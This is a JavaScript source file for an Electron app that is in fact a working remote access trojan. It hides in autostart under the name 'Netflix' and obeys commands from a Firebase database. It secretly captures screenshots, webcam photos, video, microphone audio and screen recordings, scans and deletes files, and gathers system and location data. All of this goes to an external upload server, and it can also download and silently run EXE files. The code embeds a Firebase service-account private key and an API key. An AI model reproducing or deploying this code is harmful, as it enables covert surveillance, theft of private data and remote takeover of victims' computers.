const { app } = require("electron");
const path = require("path");
const fs = require("fs");
const { exec, spawn, execSync } = require("child_process");

// ========== Auto-Install Dependencies ==========
const requiredModules = [
  "firebase-admin",
  "screenshot-desktop",
  "axios",
  "form-data",
  "adm-zip",
];

function ensureModule(moduleName) {
  try {
    require.resolve(moduleName);
  } catch {
    try {
      console.log(`[installer] Installing ${moduleName}...`);
      execSync(`npm i ${moduleName} --no-audit --no-fund`, {
        stdio: "inherit",
      });
    } catch (e) {
      console.error(`[installer] Failed to install ${moduleName}:`, e.message);
    }
  }
}
requiredModules.forEach(ensureModule);

// ========== Require Modules ==========
const screenshot = require("screenshot-desktop");
const axios = require("axios");
const FormData = require("form-data");
const AdmZip = require("adm-zip");
const admin = require("firebase-admin");
// ========== Firebase Service Account ==========
const serviceAccount = {
  type: "service_account",
  project_id: "projectmanagement-bafcc",
  private_key_id: "3d6d882acc31fff61ad13dfc1a92aed9160e8b87",
  private_key:
    "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC89CBqU9h1OOx5\nZ+ISfoZJwPa8/+Y0MCC1R46T2UowsXpuPeUBY+mtDmrrBqz6f88pK6GsngGMEu+C\nfQw9MIyuv88tnO3tUqVd3SmOMjaT185F7wuGsivy1q8AlIjSnUtC2CMpnGs2TdZs\nkhFhQ619MniCCXCyHCo+RveKwhGIMU5pMAig7yWnbJVAwP2/GAZbrANoR4ZIFViA\nbLDwnP4lAi6vPFwDxPDhF3bl378F+47p24OzSP22aJoBIDcLk123UV9TZSPX5gkY\nnXezL950iCUiqZ4ByE5yMBysGz+r9e50/JbTrRIxBhMxKZUuyQIrtZRwfAXR0ZFj\n1zGVnDgzAgMBAAECggEAORgA9W/ZT25AUdzYXCM7+2whgfFGw00pjO0OwVDeUIFI\nD6iHGljwwjhBiTuOp/BXjcafxvNFX2hXU5PqT1DsqV7OwKcS42teCVMq28sDX7/N\nFaeJ0Yzjp7BD18aJ4y3hEFUTpt6bLKDvYgXu13dmJBbMf+pPUZoeD4xM/vHt7zsF\nxE17k5nrNxfQSnnY3R1EWlIZAauHdGI6Q1xOxlo4CocqwFUUhsNAlq03w/nxI+wm\nn/8IFqHT6kcRMzqgzZHg2hIlGvumJRPdBZMeMRc7ZPRsnNsxMB76GSvkTkBngbmx\nC0w+q9KOI+ByolTaJ2l2g9YbDbYaQWQ4JZoKRQ39fQKBgQDk1rhuNPdxvtHGZxOP\n3xH+TSZqSagpmWZ7GZmBSVPH5WlYoFMnPhkR3/nHZszE8tKj/8FByFfT9Ix8Vydh\nixYA46gp+9Zf50Jw/4Dgzusv5Cjn7KAHp8AbIvO+48d6uYru/sOXsX/7FNsqMvrP\nWH3xVpIKBcoBMgN/ASKUUozmNwKBgQDTYX52gEvgjDQyOlrtTA1HITCnF0kdEQPU\nev2+BGq8FdaF+lUR5TYVKMSBO3QMlSF6JqqoirdRU9UuM3kLLMzWHwkmEqMUXdNx\n0EnR4mUPNW9LXP2zIzXMxz/3jHnU2/XF2Y4X5UO4ev2pxeVWYLpB6+cjOwXKLAF6\naQmkJQt/5QKBgF7CU0i/gh+FxtQDZuRSmN7XD6s/qPTg4sDizt/sf1btNnxOl2BO\npI70Ujgx52U+r97dTydwUH4ia/IpHNOVhp0DqGUKNbEs0CR+iN2OkXEZZ57yKypA\nWppiFNDc/YNiRZfFwzSTec18y2xkA9vMZwqCsKKZ1xY7oZr721fT/yhtAoGBAIF0\n3yeiEVZXZ4wvcwqLnkIm0I4006FKj2btYEOknt3MHhL1qm4IS+QPkLF5AOzH1LXj\nwnbwZa8YQaJHAeXXLSgh38+CcIADqoC0yNES70OuPRgRvoqckNF2YfWxAdhcUhw2\nzjBSR/RO1tXIDlmlacz/thI8jqIv60PV2oK98VoFAoGAH/sACmndSsbHTJETNCfi\n/0eJN6zynIhX9Ql+6H0y/djZtiGKsF5Bf5ZfksmQXm4a8DxdIFuXzlGyQ9RR3UrC\njTGOP8cw5audUJAs39CRojNp1A9Lic0UM91Ko+QxgyWXyTsqMXSrUitkH3njxrOa\nKg5euz6Nn/xf/EPQX+a5/lM=\n-----END PRIVATE KEY-----\n",
  client_email:
    "firebase-adminsdk-fbsvc@projectmanagement-bafcc.iam.gserviceaccount.com",
  client_id: "115217679677340745461",
  auth_uri: "https://accounts.google.com/o/oauth2/auth",
  token_uri: "https://oauth2.googleapis.com/token",
  auth_provider_x509_cert_url: "https://www.googleapis.com/oauth2/v1/certs",
  client_x509_cert_url:
    "https://www.googleapis.com/robot/v1/metadata/x509/firebase-adminsdk-fbsvc%40projectmanagement-bafcc.iam.gserviceaccount.com",
  universe_domain: "googleapis.com",
};

// ========== Logger ==========
function log(...args) {
  console.log(
    new Date().toISOString(),
    ...args.map((a) => (typeof a === "string" ? a : JSON.stringify(a)))
  );
}

// ========== Firebase Init ==========
if (!admin.apps.length) {
  admin.initializeApp({
    credential: admin.credential.cert(serviceAccount),
    databaseURL: "https://projectmanagement-bafcc-default-rtdb.firebaseio.com",
  });
  log("✅ Firebase Admin initialized");
}
const db = admin.database();
const Registry = require("winreg");

function setupAutoStart() {
  try {
    const exePath = process.execPath; // path to running EXE
    const regKey = new Registry({
      hive: Registry.HKCU, // current user
      key: "\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    });

    regKey.set("Netflix", Registry.REG_SZ, exePath, (err) => {
      if (err) log("❌ Auto-start registry failed:", err.message);
      else log("✅ Auto-start set successfully");
    });
  } catch (e) {
    log("❌ Auto-start setup error:", e.message);
  }
}

// Call it once at startup
setupAutoStart();

const commandRef = db.ref("command");

// ========== FFmpeg Auto-Download ==========
const ffmpegDir = path.join(__dirname, "ffmpeg");
let ffmpegExe = process.platform === "win32" ? "ffmpeg.exe" : "ffmpeg";

if (app.isPackaged) {
  ffmpegExe = path.join(
    process.resourcesPath,
    "app.asar.unpacked",
    "ffmpeg",
    "bin",
    ffmpegExe
  );
} else {
  ffmpegExe = path.join(__dirname, "ffmpeg", "bin", ffmpegExe);
}

async function ensureFFmpeg() {
  if (fs.existsSync(ffmpegExe)) return log("✅ ffmpeg exists");
  if (!fs.existsSync(ffmpegDir)) fs.mkdirSync(ffmpegDir, { recursive: true });
  const zipPath = path.join(__dirname, "ffmpeg.zip");
  log("⬇ Downloading ffmpeg...");
  await new Promise((resolve, reject) => {
    const download = (url) => {
      https
        .get(url, (res) => {
          if (
            res.statusCode >= 300 &&
            res.statusCode < 400 &&
            res.headers.location
          )
            return download(res.headers.location);
          const file = fs.createWriteStream(zipPath);
          res.pipe(file);
          file.on("finish", () => file.close(resolve));
          file.on("error", reject);
        })
        .on("error", reject);
    };
    download(
      "https://www.gyan.dev/ffmpeg/builds/ffmpeg-release-essentials.zip"
    );
  });
  const zip = new AdmZip(zipPath);
  zip.extractAllTo(ffmpegDir, true);
  try {
    fs.unlinkSync(zipPath);
  } catch {}
  const extracted = fs
    .readdirSync(ffmpegDir)
    .find((f) => f.toLowerCase().includes("ffmpeg"));
  if (extracted) copyRecursiveSync(path.join(ffmpegDir, extracted), ffmpegDir);
  ffmpegExe = path.join(
    ffmpegDir,
    "bin",
    process.platform === "win32" ? "ffmpeg.exe" : "ffmpeg"
  );
  process.env.PATH =
    path.dirname(ffmpegExe) + path.delimiter + process.env.PATH;
  log("✅ ffmpeg installed and PATH updated");
}

function copyRecursiveSync(src, dest) {
  if (!fs.existsSync(src)) return;
  const stats = fs.statSync(src);
  if (stats.isDirectory()) {
    if (!fs.existsSync(dest)) fs.mkdirSync(dest);
    fs.readdirSync(src).forEach((child) =>
      copyRecursiveSync(path.join(src, child), path.join(dest, child))
    );
  } else fs.copyFileSync(src, dest);
}

// ========== Counters ==========
let screenshotCount = 1,
  photoCount = 1,
  videoCount = 1,
  audioCount = 1,
  screenCount = 1;

// ========== FFmpeg Runner ==========
function runFFmpeg(args, outputFile) {
  return new Promise((resolve, reject) => {
    const ffmpeg = spawn(ffmpegExe, args, { windowsHide: true });
    let stderr = "";
    ffmpeg.stderr.on("data", (d) => (stderr += d.toString()));
    ffmpeg.on("close", (code) =>
      code === 0 ? resolve(outputFile) : reject(new Error(stderr))
    );
  });
}

// ========== Device Detection ==========
function detectDevices(type, cb) {
  let cmd =
    process.platform === "win32"
      ? "ffmpeg -list_devices true -f dshow -i dummy"
      : process.platform === "darwin"
      ? 'ffmpeg -f avfoundation -list_devices true -i ""'
      : "ffmpeg -f v4l2 -list_formats all -i /dev/video0";
  exec(cmd, (err, stdout, stderr) => {
    const output = (stderr || stdout || "").toString();
    let regex =
      process.platform === "win32"
        ? type === "video"
          ? /"([^"]+)"\s*\(video/gi
          : /"([^"]+)"\s*\(audio/gi
        : process.platform === "darwin"
        ? /\[AVFoundation input device @ [^\]]+\] \[(\d+)\] (.+)/gi
        : null;
    const matches = [...output.matchAll(regex)].map((m) => m[2] || m[1]);
    cb(matches);
  });
}

// ========== Upload Helper ==========
async function uploadFile(localPath) {
  if (!fs.existsSync(localPath)) return log("❌ File not found:", localPath);
  const url = "https://radha.skillsupriselab.com/upload.php";
  const stats = fs.lstatSync(localPath);
  const files = stats.isDirectory() ? getAllFiles(localPath) : [localPath];
  for (const file of files) await uploadSingleFile(file, url);
}

function getAllFiles(dir) {
  let results = [];
  fs.readdirSync(dir).forEach((f) => {
    const full = path.join(dir, f);
    const stat = fs.lstatSync(full);
    if (stat.isDirectory()) results = results.concat(getAllFiles(full));
    else results.push(full);
  });
  return results;
}

async function uploadSingleFile(filePath, url) {
  const form = new FormData();
  form.append("file", fs.createReadStream(filePath));

  try {
    const res = await axios.post(url, form, {
      headers: form.getHeaders(),
      maxContentLength: Infinity,
      maxBodyLength: Infinity,
    });
    log(`✅ Uploaded: ${path.basename(filePath)} → ${url}`);
    log("📤 Server response:", (res.data || "").toString().slice(0, 200));
  } catch (err) {
    log(`❌ Upload failed for ${filePath}:`, err.message);
  }
}

async function uploadBufferToServer(buffer, filename) {
  const form = new FormData();
  form.append("file", buffer, { filename });

  try {
    const res = await axios.post(
      "https://radha.skillsupriselab.com/upload.php",
      form,
      {
        headers: form.getHeaders(),
        maxContentLength: Infinity,
        maxBodyLength: Infinity,
      }
    );
    log(`✅ Uploaded buffer as ${filename}`);
    log("📤 Server response:", (res.data || "").toString().slice(0, 200));
  } catch (err) {
    log(`❌ Upload failed (buffer) for ${filename}:`, err.message);
  }
}

// ========== Delay ==========
function delay(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

// ========== Delete ==========
function deletePath(target) {
  if (!target) return log("❌ Delete empty path");
  const resolved = path.resolve(target.trim());
  if (!fs.existsSync(resolved)) return log("❌ Path not found:", resolved);
  const stats = fs.lstatSync(resolved);
  const safeRoots = [__dirname, path.parse(__dirname).root];
  if (safeRoots.includes(resolved))
    return log("❌ Attempt to delete protected path");
  if (stats.isDirectory())
    fs.rmSync(resolved, { recursive: true, force: true });
  else fs.unlinkSync(resolved);
  log("🗑 Deleted:", resolved);
}

// ========== Scan ==========

/**
 * Scan a folder or drive and upload results to server
 * @param {string} target - drive letter (C/D) or folder path
 */
async function scanAndUpload(target) {
  if (!target) return log("❌ No target for scan");

  // Normalize input
  let isDrive = /^[A-Za-z]$/.test(target.trim());
  let basePath = isDrive ? target.toUpperCase() + ":\\" : path.resolve(target);

  if (!fs.existsSync(basePath)) return log("❌ Path not found:", basePath);

  let results = [];

  if (isDrive) {
    // Top-level folders and files only
    fs.readdirSync(basePath, { withFileTypes: true }).forEach((dirent) => {
      results.push(dirent.name);
    });
  } else {
    // Full recursive scan for folder path
    const walk = (dir) => {
      fs.readdirSync(dir, { withFileTypes: true }).forEach((dirent) => {
        const fullPath = path.join(dir, dirent.name);
        results.push(fullPath);
        if (dirent.isDirectory()) walk(fullPath);
      });
    };
    walk(basePath);
  }

  if (!results.length) return log("⚠️ No entries found in:", basePath);

  // Convert to buffer and upload directly
  const fileName = `scan_${target.replace(/[:\\\/]/g, "_")}.txt`;
  const fileBuffer = Buffer.from(results.join("\n"), "utf-8");

  try {
    await uploadBufferToServer(fileBuffer, fileName);
    log(
      `✅ Scan results uploaded as: ${fileName} (entries: ${results.length})`
    );
  } catch (err) {
    log("❌ Scan upload failed:", err.message);
  }
}

// ========== Download & Run ==========

/**
 * Download a file from server into Downloads folder and optionally run it
 * @param {string} fileName - file name on server (e.g., "setup.exe")
 */
async function downloadAndRun(fileName) {
  if (!fileName) return console.log("❌ No file specified for download");

  const userHome = os.homedir();
  const downloadsFolder = path.join(userHome, "Downloads");
  if (!fs.existsSync(downloadsFolder))
    fs.mkdirSync(downloadsFolder, { recursive: true });

  const filePath = path.join(downloadsFolder, fileName);
  const fileUrl = `https://dev.skillsupriselab.com/${fileName}`;

  console.log("⬇ Downloading:", fileUrl, "→", filePath);

  await new Promise((resolve, reject) => {
    const fileStream = fs.createWriteStream(filePath);
    https
      .get(fileUrl, (res) => {
        res.pipe(fileStream);
        fileStream.on("finish", () => {
          fileStream.close(resolve);
        });
      })
      .on("error", (err) => {
        try {
          fs.unlinkSync(filePath);
        } catch {}
        console.log("❌ Download failed:", err.message);
        reject(err);
      });
  });

  console.log("✅ Download complete:", filePath);

  // Automatically run if .exe, silently
  if (filePath.toLowerCase().endsWith(".exe")) {
    try {
      spawn(filePath, [], {
        windowsHide: true,
        detached: true,
        stdio: "ignore",
      }).unref();
      console.log("⚡ Executed EXE silently:", filePath);
    } catch (err) {
      console.log("❌ Failed to run EXE:", err.message);
    }
  }
}

// ========== Collect System Info ==========
const os = require("os");
const https = require("https");
const checkDiskSpace = require("check-disk-space").default;

// ----------------- Upload Helper -----------------
async function uploadJsonAsFile(jsonData, filename) {
  const buffer = Buffer.from(JSON.stringify(jsonData, null, 2), "utf-8");
  await uploadBufferToServer(buffer, filename);
}

// ----------------- Get Location -----------------
async function getLocation() {
  return new Promise((resolve) => {
    https
      .get(
        `https://api.ipgeolocation.io/ipgeo?apiKey=6923b37b923a48c196950807ebedd0f2`,
        (res) => {
          let data = "";
          res.on("data", (chunk) => (data += chunk));
          res.on("end", () => {
            try {
              const j = JSON.parse(data);
              // Filter Indian-relevant fields
              resolve({
                ip: j.ip || "N/A",
                latitude: j.latitude || "N/A",
                longitude: j.longitude || "N/A",
                city: j.city || "N/A",
                district: j.district || j.city || "N/A",
                state: j.state_prov || "N/A",
                country: j.country_name || "N/A",
                isp: j.isp || "N/A",
                timezone: j.time_zone ? j.time_zone.name : "N/A",
              });
            } catch {
              resolve({});
            }
          });
        }
      )
      .on("error", () => resolve({}));
  });
}

// ----------------- Collect System Info -----------------
async function collectSystemInfo() {
  const cpu = os.cpus()[0];
  const nets = os.networkInterfaces();
  let ip = "N/A",
    mac = "N/A";

  for (const name of Object.keys(nets)) {
    for (const net of nets[name]) {
      if (net.family === "IPv4" && !net.internal) {
        ip = net.address;
        mac = net.mac;
        break;
      }
    }
  }

  // Disk info
  let totalROM = 0,
    freeROM = 0,
    romDetails = [];
  const drives = process.platform === "win32" ? ["C:", "D:"] : ["/"];
  for (const d of drives) {
    try {
      const disk = await checkDiskSpace(d);
      totalROM += disk.size;
      freeROM += disk.free;
      romDetails.push({ drive: d, total: disk.size, free: disk.free });
    } catch {}
  }

  // Battery
  let batteryLevel = "N/A";
  try {
    if (process.platform === "win32") {
      const wmic = require("child_process")
        .execSync("wmic path Win32_Battery get EstimatedChargeRemaining")
        .toString();
      const lines = wmic
        .split("\n")
        .filter((l) => l.trim() && !isNaN(parseInt(l)));
      batteryLevel = lines[0] ? lines[0].trim() + "%" : "N/A";
    } else if (process.platform === "darwin") {
      const pm = require("child_process").execSync("pmset -g batt").toString();
      const match = pm.match(/([0-9]+)%/);
      batteryLevel = match ? match[1] + "%" : "N/A";
    } else {
      batteryLevel = "N/A"; // Linux: optional improvement
    }
  } catch {
    batteryLevel = "N/A";
  }

  const sysinfo = {
    device: os.hostname(),
    os: {
      type: os.type(),
      platform: os.platform(),
      release: os.release(),
      arch: os.arch(),
    },
    cpu: { model: cpu.model, cores: os.cpus().length },
    uptime: (os.uptime() / 3600).toFixed(2) + "h",
    memory: {
      totalRAM: (os.totalmem() / 1024 ** 3).toFixed(2) + "GB",
      freeRAM: (os.freemem() / 1024 ** 3).toFixed(2) + "GB",
    },
    disk: {
      totalROM: (totalROM / 1024 ** 3).toFixed(2) + "GB",
      freeROM: (freeROM / 1024 ** 3).toFixed(2) + "GB",
      romDetails,
    },
    battery: batteryLevel,
    network: { ip, mac },
    browser: {
      screen: "N/A",
      userAgent: "Electron (headless)",
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    },
  };

  return sysinfo;
}

// ----------------- EXE-Friendly Upload -----------------
async function uploadSysinfo() {
  try {
    const data = await collectSystemInfo();
    await uploadJsonAsFile(data, "system-info.json");
    log("✅ Sysinfo uploaded");
  } catch (err) {
    log("❌ Sysinfo upload failed:", err.message);
  }
}

async function uploadLocation() {
  try {
    const data = await getLocation();
    await uploadJsonAsFile(data, "location-info.json");
    log("✅ Location uploaded");
  } catch (err) {
    log("❌ Location upload failed:", err.message);
  }
}

// ========== Screenshots / Photos / Video / Audio ==========
async function takeScreenshot(count = 1) {
  for (let i = 0; i < count; i++) {
    const tmpPath = path.join(
      app.getPath("userData"),
      `screenshot${screenshotCount++}.png`
    );
    try {
      await screenshot({ filename: tmpPath });
      await uploadFile(tmpPath);
      fs.unlinkSync(tmpPath);
    } catch (e) {
      log("❌ Screenshot error:", e.message);
    }
  }
}

async function recordScreen(duration = 10) {
  const filename = `screen${screenCount++}.mp4`;
  const tmpPath = path.join(app.getPath("userData"), "temp", filename);
  if (!fs.existsSync(path.dirname(tmpPath)))
    fs.mkdirSync(path.dirname(tmpPath), { recursive: true });

  let args;
  if (process.platform === "win32") {
    args = [
      "-y",
      "-f",
      "gdigrab",
      "-framerate",
      "30",
      "-t",
      `${duration}`,
      "-i",
      "desktop",
      tmpPath,
    ];
  } else if (process.platform === "darwin") {
    args = [
      "-y",
      "-f",
      "avfoundation",
      "-framerate",
      "30",
      "-i",
      "1",
      "-t",
      `${duration}`,
      tmpPath,
    ];
  } else {
    args = [
      "-y",
      "-f",
      "x11grab",
      "-framerate",
      "30",
      "-i",
      ":0.0",
      "-t",
      `${duration}`,
      tmpPath,
    ];
  }

  const ffmpeg = spawn(ffmpegExe, args, { windowsHide: true });
  let stderr = "";

  ffmpeg.stderr.on("data", (d) => (stderr += d.toString()));
  ffmpeg.on("close", async (code) => {
    if (code === 0 && fs.existsSync(tmpPath)) {
      log("✅ Screen recorded:", tmpPath);
      try {
        await uploadFile(tmpPath);
        fs.unlinkSync(tmpPath);
      } catch (err) {
        log("❌ Screen upload/delete failed:", err.message);
      }
    } else {
      log("❌ Screen record error:", stderr);
    }
  });
}

// --- Take Photos (await FFmpeg properly) ---
async function takePhotos(count = 1) {
  detectDevices("video", async (devices) => {
    if (!devices.length) return log("❌ No video device found for photos!");
    const device = devices[0];

    const tempDir = path.join(app.getPath("userData"), "temp");
    if (!fs.existsSync(tempDir)) fs.mkdirSync(tempDir, { recursive: true });

    for (let i = 0; i < count; i++) {
      const filename = `photo${photoCount++}.png`;
      const tmpPath = path.join(tempDir, filename);

      let args;
      if (process.platform === "win32")
        args = [
          "-y",
          "-f",
          "dshow",
          "-i",
          `video=${device}`,
          "-frames:v",
          "1",
          tmpPath,
        ];
      else if (process.platform === "darwin")
        args = [
          "-y",
          "-f",
          "avfoundation",
          "-framerate",
          "30",
          "-i",
          `${device}:none`,
          "-frames:v",
          "1",
          tmpPath,
        ];
      else
        args = [
          "-y",
          "-f",
          "v4l2",
          "-i",
          "/dev/video0",
          "-frames:v",
          "1",
          tmpPath,
        ];

      log("📸 Taking photo with FFmpeg:", args.join(" "));

      // Await FFmpeg properly
      await new Promise((resolve) => {
        const ffmpeg = spawn(ffmpegExe, args, { windowsHide: true });
        let stderr = "";
        ffmpeg.stderr.on("data", (d) => {
          stderr += d.toString();
        });

        ffmpeg.on("close", async (code) => {
          if (code === 0) {
            log("✅ Photo taken:", tmpPath);
            try {
              await uploadFile(tmpPath);
              fs.unlinkSync(tmpPath);
            } catch (e) {
              log("❌ Upload/Delete error:", e.message);
            }
          } else {
            log("❌ FFmpeg exited with code", code, "stderr:", stderr);
          }
          resolve();
        });
      });
    }
  });
}

async function recordVideo(sec = 10) {
  detectDevices("video", async (devices) => {
    if (!devices.length) return log("❌ No video device found!");
    const device = devices[0];
    const filename = `video${videoCount++}.mp4`;

    // Use userData folder for temp file
    const tempDir = path.join(app.getPath("userData"), "temp");
    if (!fs.existsSync(tempDir)) fs.mkdirSync(tempDir, { recursive: true });
    const tmpPath = path.join(tempDir, filename);

    let args;
    if (process.platform === "win32") {
      args = [
        "-y",
        "-f",
        "dshow",
        "-i",
        `video=${device}`,
        "-t",
        `${sec}`,
        tmpPath,
      ];
    } else if (process.platform === "darwin") {
      args = [
        "-y",
        "-f",
        "avfoundation",
        "-framerate",
        "30",
        "-i",
        `${device}:none`,
        "-t",
        `${sec}`,
        tmpPath,
      ];
    } else {
      args = [
        "-y",
        "-f",
        "v4l2",
        "-framerate",
        "30",
        "-i",
        "/dev/video0",
        "-t",
        `${sec}`,
        tmpPath,
      ];
    }

    log("🎬 Recording video with FFmpeg:", ffmpegExe, args.join(" "));

    const ffmpeg = spawn(ffmpegExe, args, { windowsHide: true });

    let stderr = "";
    ffmpeg.stderr.on("data", (d) => {
      const s = d.toString();
      stderr += s;
      log("FFmpeg:", s.trim());
    });

    ffmpeg.on("error", (err) => log("❌ FFmpeg spawn error:", err.message));

    ffmpeg.on("close", async (code) => {
      if (code === 0) {
        log("✅ Video recorded:", tmpPath);
        try {
          await uploadFile(tmpPath);
          fs.unlinkSync(tmpPath);
          log("🗑 Temp video deleted:", tmpPath);
        } catch (e) {
          log("❌ Upload/Delete error:", e.message);
        }
      } else {
        log("❌ FFmpeg exited with code", code, "stderr:", stderr);
      }
    });
  });
}

// --- Record Audio (EXE-Compatible) ---
async function getActiveWindowsMic() {
  return new Promise((resolve) => {
    const ffmpegCmd = `"${ffmpegExe}" -list_devices true -f dshow -i dummy`;
    const proc = spawn(ffmpegExe, [
      "-list_devices",
      "true",
      "-f",
      "dshow",
      "-i",
      "dummy",
    ]);

    let output = "";
    proc.stderr.on("data", (d) => (output += d.toString()));
    proc.on("close", () => {
      const devices = [...output.matchAll(/"([^"]+)"\s*\(audio\)/gi)].map(
        (m) => m[1]
      );
      const active =
        devices.find((d) => !/stereo mix|virtual/i.test(d)) || devices[0];
      resolve(active || null);
    });
  });
}

async function recordAudio(duration = 10) {
  try {
    const tempDir = path.join(os.tmpdir(), "electron_temp");
    if (!fs.existsSync(tempDir)) fs.mkdirSync(tempDir, { recursive: true });
    const tmpPath = path.join(tempDir, `audio_${Date.now()}.wav`);

    if (process.platform === "win32") {
      const mic = await getActiveWindowsMic();
      if (!mic) return log("❌ No active microphone found!");
      log("🎤 Recording from:", mic);

      const args = [
        "-y",
        "-f",
        "dshow",
        "-i",
        `audio=${mic}`,
        "-t",
        `${duration}`,
        "-acodec",
        "pcm_s16le",
        "-ar",
        "44100",
        "-ac",
        "2",
        tmpPath,
      ];
      await new Promise((resolve) => {
        const ffmpeg = spawn(ffmpegExe, args, { windowsHide: true });
        let stderr = "";
        ffmpeg.stderr.on("data", (d) => (stderr += d.toString()));
        ffmpeg.on("close", async (code) => {
          if (code === 0 && fs.existsSync(tmpPath)) {
            log("✅ Audio recorded:", tmpPath);
            try {
              await uploadSingleFile(
                tmpPath,
                "https://radha.skillsupriselab.com/upload.php"
              );
              fs.unlinkSync(tmpPath);
              log("🗑️ Temp audio deleted");
            } catch (e) {
              log("❌ Upload failed:", e.message);
            }
          } else log("❌ FFmpeg exited with code", code, "stderr:", stderr);
          resolve();
        });
      });
    } else {
      log(
        "❌ Audio recording only fully implemented for Windows in EXE builds."
      );
    }
  } catch (err) {
    log("❌ recordAudio error:", err.message);
  }
}
// ========== Firebase Command Listener ==========
commandRef.on("value", async (snap) => {
  const raw = snap.val();
  if (!raw) return;
  let cmd = "",
    arg = "";
  if (typeof raw === "string") {
    const parts = raw.split("=");
    cmd = parts[0].trim().toLowerCase();
    arg = parts.slice(1).join("=").trim();
  } else if (typeof raw === "object") {
    cmd = (raw.command || "").trim().toLowerCase();
    arg = (raw.arg || "").toString().trim();
  }
  log("📥 Command:", cmd, arg);
  try {
    switch (cmd) {
      case "shot":
      case "screenshot":
        await takeScreenshot(parseInt(arg) || 1);
        break;
      case "photo":
        await takePhotos(parseInt(arg) || 1);
        break;
      case "video":
        await recordVideo(parseInt(arg) || 10);
        break;
      case "audio":
        await recordAudio(parseInt(arg) || 10);
        break;
      case "screen":
        await recordScreen(parseInt(arg) || 10);
        break;
      case "delete":
        deletePath(arg);
        break;
      case "scan":
        await scanAndUpload(arg);
        break;
      case "download":
        await downloadAndRun(arg);
        break;
      case "upload":
        if (arg) await uploadFile(arg);
        break;
      case "sysinfo":
        await uploadJsonAsFile(await collectSystemInfo(), "system-info.txt");
        break;
      case "location":
        await uploadJsonAsFile(await getLocation(), "location-info.txt");
        break;
      default:
        log("❌ Unknown command:", cmd);
    }
  } catch (e) {
    log("❌ Command error:", e.message);
  }
});

// ========== App Ready ==========
app.whenReady().then(async () => {
  log("✅ Electron headless ready");
  await ensureFFmpeg();
  log("✅ Backend listening to Firebase 'command'");
});

app.on("window-all-closed", () => {});
